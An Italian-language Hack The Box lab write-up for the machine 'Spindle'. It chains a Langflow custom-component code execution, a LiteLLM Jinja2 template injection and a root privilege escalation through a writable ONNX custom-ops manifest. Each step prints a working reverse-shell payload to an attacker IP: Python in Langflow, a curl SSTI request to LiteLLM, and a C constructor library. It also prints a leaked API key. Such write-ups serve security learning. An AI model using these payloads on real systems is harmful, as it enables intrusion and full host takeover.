# Spindle

**Target:** `10.129.1.184`
**Parrot:** `10.10.14.195`
## 1. Ricognizione

La scansione TCP completa individua SSH e HTTP:

```
**sudo nmap -p- --open -sS --min-rate 5000 -n 10.129.104.135 -oG porte**
Starting Nmap 7.95 ( https://nmap.org ) at 2026-12-12 15:13 CET
Nmap scan report for 10.129.1.184
Host is up (0.031s latency).
Not shown: 65421 closed tcp ports (reset), 112 filtered tcp ports (no-response)
Some closed ports may be reported as filtered due to --defeat-rst-ratelimit
PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http

Nmap done: 1 IP address (1 host up) scanned in 12.97 seconds
```

```
**sudo nmap -sC -sV -O  -p22,80 10.129.1.184 -oN servizi**
Starting Nmap 7.95 ( https://nmap.org ) at 2026-12-12 15:14 CET
Nmap scan report for spindle (10.129.1.184)
Host is up (0.027s latency).

PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 10.2p1 Ubuntu 2ubuntu3.8 (Ubuntu Linux; protocol 2.0)
80/tcp open  http    nginx 1.28.3 (Ubuntu)
|_http-title: Did not follow redirect to http://spindle.htb/
|_http-server-header: nginx/1.28.3 (Ubuntu)
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Aggressive OS guesses: Linux 4.15 - 5.19 (96%), HP P2000 G3 NAS device (93%), Android 10 - 12 (Linux 4.14 - 4.19) (93%), Linux 3.2 - 4.14 (93%), Linux 5.0 - 5.14 (93%), Linux 2.6.32 - 3.10 (93%), OpenWrt 21.02 (Linux 5.4) (92%), OpenWrt 22.03 (Linux 5.10) (92%), MikroTik RouterOS 7.2 - 7.5 (Linux 5.6.3) (92%), Linux 3.10 - 4.11 (91%)
No exact OS matches for host (test conditions non-ideal).
Network Distance: 2 hops
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 12.24 seconds
```

Sulla porta **22** risponde OpenSSH; sulla **80** nginx reindirizza a `http://spindle.htb/`. Per raggiungere il sito dal browser della Parrot si associa il nome all’IP corrente inserendo inel file `etc/hosts`:

```
10.129.1.184 spindle.htb
```

Se apriamo il sito troviamo la dasboard di **Langflow 1.10.0**. La dashboard mostra i flow senza chiedere credenziali. Il login automatico permette di aprire un flow e aggiungere un **Custom Component**, il cui codice Python viene eseguito dal backend.
## 2. Langflow — CVE-2026-9198

La versione 1.10.0 di Langflow è vulnerabile alla **CVE-2026-9198**. Si tratta di una vulnerabilità critica di esecuzione remota di codice (RCE) non autenticata. Consente a un attaccante remoto di ottenere il controllo completo del server concatenando un bypass dell'autenticazione con un difetto di iniezione di codice.

Langflow permette di aprire e modificare i flow senza un login manuale. La **CVE-2026-9198** viene sfruttata facendo eseguire al backend il codice Python di un **Custom Component**.
### 2.1 Ricavare i valori per la richiesta

1. Apri **Starter Project → Spindle Model Health Check**. Nell’URL compare un percorso simile a:

```
http://spindle.htb/flow/73a1bcff-76ae-428f-a1c9-a7d7256cd7ea/folder/...
```

L’UUID dopo `/flow/` è il **`flow_id`** (salvalo). L’UUID dopo `/folder/` identifica invece la cartella e non serve alla richiesta.

2. Aggiungi un **Custom Component** (click su **New Custom Component**), lasciando per il momento il codice innocuo predefinito. 
3. Apri gli strumenti sviluppatore del browser (F12), scheda **Network**, e premi **▶** sul nodo. Nella richiesta `POST` di build, apri **Headers → Request URL**. L’URL contiene una parte simile a:

```
/api/v1/build/73a1bcff-76ae-428f-a1c9-a7d7256cd7ea/flow?stop_component_id=CustomComponent-pG5dr&...
```

Il valore di `stop_component_id` è l’**ID del nodo** (salvalo). Va letto dalla tua richiesta: cambia se ricrei il componente. Conviene ricavarlo _prima_ di inserire il payload, perché premere ▶ esegue il codice del nodo.

4. In `http://spindle.htb/docs`, la voce **POST `/api/v1/build/{flow_id}/flow`** documenta `event_delivery=direct`. Questa modalità restituisce gli eventi del build nella stessa risposta. Il corpo `{}` è sufficiente perché il flow e il componente sono già salvati sul server. `log_builds=true` abilita la registrazione del build; non è il parametro che provoca l’esecuzione.
### 2.2 Inserire ed eseguire il payload

Nel menu **Code** del Custom Component: 

![](https://github.com/Xerand/Macchine-Hack-the-Box/blob/main/images/Pasted%20image%2020261212154901.png)

sostituisci `build_output()` con:

```
def build_output(self) -> Data:
    __import__("subprocess").Popen(["/bin/bash", "-c", "/bin/bash -i >& /dev/tcp/10.10.14.195/4444 0>&1"], start_new_session=True)
    data = Data(value="ok")
    self.status = data
    return data
```

Salva il componente. Sulla Parrot avvia il listener:

```
nc -lvnp 4444
```

Infine usa i **due ID ricavati dalla tua interfaccia** nella richiesta di build:

```
# questo è il comando da eseguire sostituendo il flow id e l'id del nodo prima salvati. Nell'esempio:
flow id: 73a1bcff-76ae-428f-a1c9-a7d7256cd7ea
id nodo: CustomComponent-pG5dr

curl -sS -X POST 'http://spindle.htb/api/v1/build/73a1bcff-76ae-428f-a1c9-a7d7256cd7ea/flow?stop_component_id=CustomComponent-pG5dr&log_builds=true&event_delivery=direct' -H 'Content-Type: application/json' --data '{}'
```

Il backend esegue `build_output()` del nodo indicato da `stop_component_id`; `subprocess.Popen` avvia la connessione verso la Parrot. Il listener riceve una shell come **`user`.
## 3. Enumerazione della macchina

### 3.1 Conferma di essere dentro un container Docker

Prima di pianificare qualsiasi movimento laterale, è fondamentale capire dove ci troviamo. Diversi indizi convergenti hanno confermato che la shell ottenuta era all’interno di un container Docker.

Il comando:

`hostname`

Restituisce:

`952f7dc9f296`

Un hostname composto da 12 caratteri esadecimali è il formato tipico degli ID dei container Docker (la prima parte di un ID completo). Non è un nome scelto da un amministratore, ma un identificatore generato automaticamente.

con

`ls -la /.dockerenv`

Verifichiamo che il file esiste. La sua presenza è una delle prove più dirette: Docker crea questo file vuoto nella root del container per motivi di compatibilità. La sua esistenza è quasi una firma del runtime Docker.

Il comando:

`id`

Restituisce:

`uid=1000(user) gid=0(root) groups=0(root)`

Questo è un indizio particolarmente significativo. Su un host Linux normale, un utente con `uid=1000` ha quasi sempre un gruppo primario con lo stesso `gid` (o comunque un gruppo diverso da `root`). Avere `gid=0(root)` come gruppo primario di un utente non privilegiato è un comportamento tipico di Docker quando:

- l’immagine specifica un `USER` nel Dockerfile senza creare un gruppo corrispondente in `/etc/group`, oppure
- il container viene avviato con `--user 1000` senza specificare un gruppo (`--user 1000:1000`), e Docker assegna quindi `gid=0` come fallback.

In altre parole, l’utente `user` non esiste nel file `/etc/passwd` dell’immagine con una voce completa, e Docker ha riempito il gruppo primario con `root`. Questo non conferisce privilegi reali (l’utente non può leggere file di root solo perché ha `gid=0`, a meno che i file siano `group root` e leggibili), ma è una firma del runtime.

Tutti questi elementi insieme — hostname esadecimale, `/.dockerenv` e utente con `gid=0(root)` — hanno confermato senza ambiguità che la shell era all’interno di un container Docker. Da lì, la strategia si è concentrata sul trovare un modo per raggiungere l’host.

### 3.2 Variabili d’ambiente

Il comando:

`env`

restituisce, tra l'altro:

```
...
OPENAI_API_KEY=sk-fba04132aa321ee4ad92ede1cdbeda54009a90cc3f71c872
...
LANGFLOW_PORT=7860
...
LANGFLOW_HOST=0.0.0.0
...
OPENAI_API_BASE=http://172.17.0.1:4000/v1
```

Due informazioni chiave:

- Esiste un servizio sull’**host** (`172.17.0.1`, gateway di `docker0`) sulla porta **4000**.
- Abbiamo una API key valida per quel servizio.
### 3.3 Identificazione del servizio sull’host: perché è LiteLLM

L’identificazione del servizio in ascolto su `172.17.0.1:4000` non è stata immediata, ma è emersa da una combinazione di indizi convergenti. Ecco il percorso logico.
#### 3.3.1 Primo indizio: le variabili d’ambiente del container

Dall’output di `env` nel container Langflow:

```
OPENAI_API_KEY=sk-fba04132aa321ee4ad92ede1cdbeda54009a90cc3f71c872
OPENAI_API_BASE=http://172.17.0.1:4000/v1
```

Due elementi attirano l’attenzione:

- **`OPENAI_API_BASE` punta a un indirizzo privato** (`172.17.0.1`, il gateway Docker) invece che a `https://api.openai.com`. Questo è un forte indicatore di un **proxy self-hosted** che espone un’API compatibile con OpenAI.
- **`OPENAI_API_KEY` inizia con `sk-`**, lo stesso prefisso delle chiavi OpenAI. Tuttavia, in un contesto self-hosted, è comune che il proxy riutilizzi questo formato per le proprie chiavi.

L’applicazione Langflow è configurata per usare un endpoint OpenAI-compatibile, ma l’URL non è quello ufficiale. La domanda diventa: _quale software self-hosted espone un’API OpenAI-like su una porta interna?_ LiteLLM è uno dei candidati più diffusi, insieme a vLLM, LocalAI, Ollama (che però usa un’API propria) e altri. La combinazione `OPENAI_API_BASE` + `OPENAI_API_KEY` è esattamente il modo in cui LiteLLM viene configurato come proxy.
#### 3.3.2 Secondo indizio: la struttura della risposta dell’endpoint

Proviamo ad interrogare l’endpoint con la chiave trovata:

```
curl -s -H "Authorization: Bearer sk-fba04132aa321ee4ad92ede1cdbeda54009a90cc3f71c872" http://172.17.0.1:4000/v1/models
```

Risposta:

```json
{"data":[{"id":"internal-knowledge","object":"model","created":1677610602,"owned_by":"openai"}],"object":"list"}
```

Questa risposta è **esattamente** il formato dell’endpoint `/v1/models` di OpenAI:

- La chiave `data` contiene una lista di oggetti modello.
- Ogni oggetto ha `id`, `object: "model"`, `created`, `owned_by`.
- Il campo `object` a livello radice è `"list"`.

LiteLLM implementa deliberatamente questa struttura per essere compatibile con i client OpenAI. Altri proxy (vLLM, LocalAI) possono imitarla, ma la combinazione con il nome del modello `internal-knowledge` (un nome personalizzato, non standard) suggerisce una configurazione LiteLLM con un modello definito dall’utente.
#### 3.3.3 Versione di LiteLLM

L'endpoint `openapi.json` dovrebbe restituire la versione di LiteLLM, infatti con il comando:

```
curl -sS -H 'Authorization: Bearer sk-fba04132aa321ee4ad92ede1cdbeda54009a90cc3f71c872' http://172.17.0.1:4000/openapi.json | python3 -c 'import json,sys; d=json.load(sys.stdin); print(d["info"]["title"], d["info"]["version"])'
```

Otteniamo:

```json
LiteLLM API 1.83.3
```

La versione rientra nell’intervallo della **CVE-2026-42203** (`>=1.80.5`, `<1.83.7`). 
## 4. Sfruttamento di CVE-2026-42203

### 4.1 Analisi della vulnerabilità

LiteLLM espone l'endpoint `POST /prompts/test` che accetta un template in formato _dotprompt_ e lo renderizza con **Jinja2 senza sandbox**. Qualsiasi utente autenticato (anche con API key a basso privilegio) può iniettare un template che accede agli oggetti interni di Python ed esegue comandi nel processo del proxy.

Il proxy gira **sull'host** con utente `litellm` (uid 1001), quindi l'esecuzione di comandi avviene direttamente sull'host, non nel container.
### 4.2 Ottenimento della shell sull'host

Per ottenere una shell interattiva, dopo aver avviato un listener
```
nc -lvnp 4445
```

Lanciamo il comando:

```
curl -s -X POST http://172.17.0.1:4000/prompts/test -H "Authorization: Bearer sk-fba04132aa321ee4ad92ede1cdbeda54009a90cc3f71c872" -H "Content-Type: application/json" -d '{"dotprompt_content": "---\nmodel: internal-knowledge\n---\n\n{{ cycler.__init__.__globals__[\"os\"].popen(\"bash -c \\\"bash -i >& /dev/tcp/10.10.14.195/4445 0>&1\\\"\").read() }}", "prompt_variables": {}}'
```

Sul listener arriva una shell:

`litellm@spindle:/opt/litellm$`

Siamo passati dal container **Langflow** all'host `spindle`, come utente **litellm**.
### 4.3 User flag

Nella cartella `/home/litellm` troviamo la user flag.
## 5. Privilege escalation

La shell ottenuta tramite LiteLLM gira come utente **`litellm` sull’host**. L’obiettivo di questa fase è trovare un’operazione eseguita da root che dipenda da file modificabili da `litellm`.
### 5.1 Individuare il processo privilegiato

L’elenco dei processi mostra un server di inferenza eseguito da root:

```
ps -eo user,pid,args | grep -E '[m]odel_server|[l]itellm'
```

- `ps -eo user,pid,args` elenca tutti i processi con utente, PID e riga di comando completa.
- Il `grep -E '[m]odel_server|[l]itellm'` è un trucco: la prima lettera tra parentesi quadre impedisce a `grep` di trovare **sé stesso** nell'output (il pattern `[m]odel_server` non corrisponde alla stringa letterale `[m]odel_server` che compare nel comando `ps`, ma corrisponde a `model_server`).

La riga decisiva è:

```
root  1365  /opt/spindle/model-loader/venv/bin/python3 /opt/spindle/model-loader/model_server.py
```

Questo fornisce **percorso dello script** e **utente che lo esegue** (root). Da qui leggiamo il codice, senza dover indovinare dove si trovi:

```
sed -n '1,240p' /opt/spindle/model-loader/model_server.py
```

All’inizio dello script compaiono queste istruzioni:

```python
sys.path.insert(0, str(Path(__file__).parent))
from load_model import MODEL_ROOT, PACKAGE, MANIFEST, inside
```

**È così che troviamo `load_model.py`.** `Path(__file__).parent` è `/opt/spindle/model-loader`; il codice aggiunge quella directory ai percorsi di importazione Python e importa il modulo `load_model`. Il file corrispondente è quindi:

```
/opt/spindle/model-loader/load_model.py
```

Lo leggiamo per capire a quali percorsi si riferiscono `PACKAGE` e `MANIFEST`:

```
sed -n '1,120p' /opt/spindle/model-loader/load_model.py
```

Il modulo definisce:

``` python
MODEL_ROOT = Path(os.environ.get("SPINDLE_MODEL_ROOT", "/var/lib/spindle/models")).resolve()
PACKAGE = (MODEL_ROOT / "current").resolve()
MANIFEST = PACKAGE / "manifest.json"
```

`model_server.py` **importa** queste definizioni. Il servizio systemd non esegue direttamente la funzione `main()` di `load_model.py`.
### 5.2 Capire perché il manifest è pericoloso

All’avvio, `model_server.py` legge `manifest.json`. Oltre al file ONNX, il manifest può indicare librerie native nell’array `custom_ops`:

```python
for relative in manifest.get("custom_ops", []):
    library = (PACKAGE / relative).resolve()
    if not inside(library):
        raise SystemExit("custom op path escapes package")
    opts.register_custom_ops_library(str(library))
```

`inside()` verifica che la libreria si trovi **dentro il package**. Non verifica però che sia stata fornita da un utente fidato. `register_custom_ops_library()` carica una libreria `.so` nel processo che esegue il server: in questo caso, un processo **root**.

Cosa fa, riga per riga:

- **`manifest.get("custom_ops", [])`**: legge dal `manifest.json` la lista `custom_ops`, che di default è vuota (`[]`). Ogni elemento è un percorso relativo a una libreria condivisa (`.so`) che il server deve caricare come "operatore custom" di ONNX Runtime.
- **`(PACKAGE / relative).resolve()`**: costruisce il percorso assoluto della libreria a partire dalla directory del package (`/var/lib/spindle/models/current`).
- **`if not inside(library): raise SystemExit(...)`**: è un **controllo di sicurezza** che impedisce il **path traversal**. Verifica che la libreria risolta sia ancora dentro `PACKAGE`, altrimenti interrompe il caricamento. Questo significa che non possiamo mettere una libreria in `/tmp` o `/etc` e puntarci dal manifest: deve essere **dentro** la directory del package.
- **`opts.register_custom_ops_library(str(library))`**: chiama l'API di ONNX Runtime che **carica dinamicamente la libreria** con `dlopen()`. Da qui in poi, la libreria viene mappata nel processo root e i suoi **constructor** (funzioni marcate `__attribute__((constructor))`) vengono eseguiti automaticamente prima di qualsiasi altra cosa.

Controlliamo chi può modificare il package e il manifest:

```
ls -ld /var/lib/spindle/models/current /var/lib/spindle/models/current/manifest.json
```

I permessi osservati sono:

```
drwxrwx--- litellm litellm  /var/lib/spindle/models/current
-rw-r--r-- litellm litellm  /var/lib/spindle/models/current/manifest.json
```

L'output mostra che sia la **directory** sia il **manifest** sono scrivibili da `litellm`. Questo è il vero difetto: un processo che gira come root carica codice da una directory controllata da un utente non privilegiato. È l'equivalente di lasciare un `LD_PRELOAD` puntato a una directory scrivibile.

Con:

```
cat /var/lib/spindle/models/current/manifest.json
```

troviamo:

```json
{
  "name": "spindle-distilgpt2",
  "format": "onnx",
  "model": "model.onnx",
  "source": "SmolLM2-135M-Instruct",
  "revision": "patched-no-kv-cache",
  "runtime": "onnxruntime",
  "inputs": {
    "input_ids": [[1, 5765, 28, 318, 257]],
    "attention_mask": [[1, 1, 1, 1, 1]],
    "position_ids": [[0, 1, 2, 3, 4]]
  },
  "custom_ops": []
}
```

La riga fondamentale è:

`"custom_ops": []`

`litellm` può **aggiungere una `.so` in `current`** e **cambiare il manifest**. Il manifest originale usa `model.onnx` e contiene `"custom_ops": []`. Il server non carica alcuna libreria custom. Il nostro obiettivo è **aggiungere una voce** a questa lista, ma solo **dopo** aver preparato la libreria, perché la modifica al manifest innesca immediatamente il meccanismo di reload.
### 5.3 Capire quando root rilegge il manifest

Una modifica al file sarebbe utile solo se il server root lo rileggesse. Le unità systemd mostrano il meccanismo:

```
systemctl cat spindle-model-loader.path spindle-model-loader.service spindle-model-server.service
```

I collegamenti importanti sono:

```
# spindle-model-loader.path
PathChanged=/var/lib/spindle/models/current/manifest.json
Unit=spindle-model-loader.service

# spindle-model-loader.service
ExecStart=/bin/systemctl restart spindle-model-server.service

# spindle-model-server.service
User=root
ExecStart=/opt/spindle/model-loader/venv/bin/python3 /opt/spindle/model-loader/model_server.py
```

Quando `litellm` modifica `manifest.json`, l’unità `.path` avvia `spindle-model-loader.service`. Quest’ultimo **riavvia** il server del modello. Il server riparte come root, rilegge il manifest e carica le librerie indicate in `custom_ops`. Non serve che `litellm` possa usare `sudo` o riavviare direttamente un servizio.

Le tre unità systemd lavorano insieme:

- **`spindle-model-loader.path`**: è una **`.path` unit**. Il suo compito è **osservare un file** e attivare un servizio quando il file cambia. La direttiva chiave è `PathChanged=/var/lib/spindle/models/current/manifest.json`. Non importa _come_ il file viene modificato: qualsiasi scrittura che ne cambi il contenuto (mtime o inode) fa scattare il trigger.
- **`spindle-model-loader.service`**: è il servizio attivato dal path unit. Il suo compito è **riavviare** `spindle-model-server.service`. Non fa altro: è un "restart trigger".
- **`spindle-model-server.service`**: esegue `/opt/spindle/model-loader/model_server.py` **come root**. All'avvio, il server legge il manifest e carica le librerie `custom_ops`.

Il flusso è:

```
manifest.json cambia
        ↓
spindle-model-loader.path (PathChanged) si attiva
        ↓
spindle-model-loader.service parte
        ↓
riavvia spindle-model-server.service
        ↓
model_server.py (root) rilegge il manifest e chiama register_custom_ops_library()
        ↓
dlopen() sulla nostra libreria → esecuzione del constructor come root
```

Questo spiega un dettaglio operativo importante: **la modifica del manifest è l'ultimo passo**. Se lo modificassimo prima di aver compilato la libreria, il server ripartirebbe, cercherebbe una libreria che non esiste e andrebbe in errore (o la salterebbe). Bisogna quindi preparare tutto e poi, come ultima azione, toccare il manifest per innescare il reload.
### 5.4 Preparare la libreria prima del riavvio

Prima della modifica, si conserva una copia del manifest originale:

```
cp -p /var/lib/spindle/models/current/manifest.json /var/lib/spindle/models/manifest.original.json
```

Poi si crea una libreria C. La funzione marcata `constructor` viene eseguita **quando la `.so` viene caricata**. Crea un processo figlio per la shell, mentre il processo principale può continuare l’avvio del modello. `RegisterCustomOps` è il simbolo che ONNX Runtime si aspetta dalla libreria:

```
cat > /tmp/spindle_ops.c <<'EOF'
#include <stddef.h>
#include <sys/types.h>
#include <unistd.h>

typedef struct OrtSessionOptions OrtSessionOptions;
typedef struct OrtApiBase OrtApiBase;
typedef struct OrtStatus OrtStatus;

__attribute__((constructor))
static void connect_back(void) {
    pid_t child = fork();
    if (child == 0) {
        setsid();
        execl("/bin/bash", "bash", "-c",
              "bash -i >& /dev/tcp/10.10.14.195/4446 0>&1",
              (char *)NULL);
        _exit(127);
    }
}

OrtStatus *RegisterCustomOps(OrtSessionOptions *options, const OrtApiBase *api) {
    (void)options;
    (void)api;
    return NULL;
}
EOF
```

La `.so` deve trovarsi dentro `current`, altrimenti il controllo `inside()` la rifiuta. La compiliamo **prima di toccare il manifest**: così, quando il watcher riavvierà il servizio, il file indicato sarà già presente.

```
gcc -shared -fPIC -O2 -Wall -Wextra -o /var/lib/spindle/models/current/spindle_ops.so /tmp/spindle_ops.c
```

- **`-shared`**: produce una **libreria condivisa** (`.so`), non un eseguibile.
- **`-fPIC`**: genera **Position Independent Code**, necessario per le librerie condivise perché devono poter essere mappate a indirizzi arbitrari.
- **`-O2`**: ottimizzazione standard.
- **`-Wall -Wextra`**: warning estesi (utile per accorgersi di errori).
- **`-o /var/lib/spindle/models/current/spindle_ops.so`**: **scrive direttamente nella directory del package**. Questo è fondamentale perché il controllo `inside()` nel codice Python richiede che la libreria sia dentro `PACKAGE`. Se la compilassimo in `/tmp` e poi la copiassimo, andrebbe bene ugualmente, ma compilarla direttamente nella destinazione è più semplice.

Sulla Parrot si apre il listener per la connessione prevista dalla libreria:

```
nc -lvnp 4446
```
### 5.5 Attivare il caricamento come root

Solo ora si modifica `custom_ops`. Il comando legge il JSON esistente, cambia **quell’array** e riscrive il manifest, preservando il nome del modello, il percorso ONNX e gli input:

```
python3 -c 'import json,pathlib; p=pathlib.Path("/var/lib/spindle/models/current/manifest.json"); d=json.loads(p.read_text()); d["custom_ops"]=["spindle_ops.so"]; p.write_text(json.dumps(d,indent=2)+"\n")'
```

Il one-liner:

- **`json.loads(p.read_text())`**: legge il manifest corrente in un dizionario Python.
- **`d["custom_ops"] = ["spindle_ops.so"]`**: aggiunge il nostro `.so` alla lista. Il percorso è **relativo** alla directory del package, come richiesto dal codice (`(PACKAGE / relative)`).
- **`p.write_text(json.dumps(d, indent=2) + "\n")`**: riscrive il manifest con indentazione leggibile. Il `+ "\n"` finale è una cortesia: molti file di configurazione terminano con newline.

La scrittura innesca questa sequenza:

```
manifest modificato
→ spindle-model-loader.path
→ spindle-model-loader.service
→ riavvio di spindle-model-server.service come root
→ register_custom_ops_library("spindle_ops.so")
→ esecuzione del constructor come root
→ connessione al listener 4446
```

Il difetto non è tecnico nel senso di un bug di memoria: è un **errore di progettazione dei permessi**. Un processo privilegiato (root) carica codice eseguibile da una directory **scrivibile da un utente non privilegiato** (`litellm`). Il controllo `inside()` protegge dal path traversal, ma non dal fatto che l'**intera directory** sia sotto il controllo dell'attaccante.

È lo stesso principio di:
- Un servizio che esegue script da una directory scrivibile dall'utente.
- Un `LD_PRELOAD` che punta a una directory scrivibile.
- Un plugin system che carica plugin da directory scrivibili.

La lezione difensiva è che qualsiasi directory da cui un processo privilegiato carica codice deve essere **non scrivibile da utenti non privilegiati** (idealmente `root:root 0755`), e il manifest stesso dovrebbe essere firmato o quantomeno validato contro un hash atteso.
### 5.6 shell root

Sul listener arriva la **shell root** (ci vuole qualche secondo). Dopo l’accesso, il manifest originale è stato ripristinato dalla copia: la libreria non compare più in `custom_ops`, mentre la shell già avviata resta disponibile come processo separato.

Nella cartella `/root` troviamo la flag root.
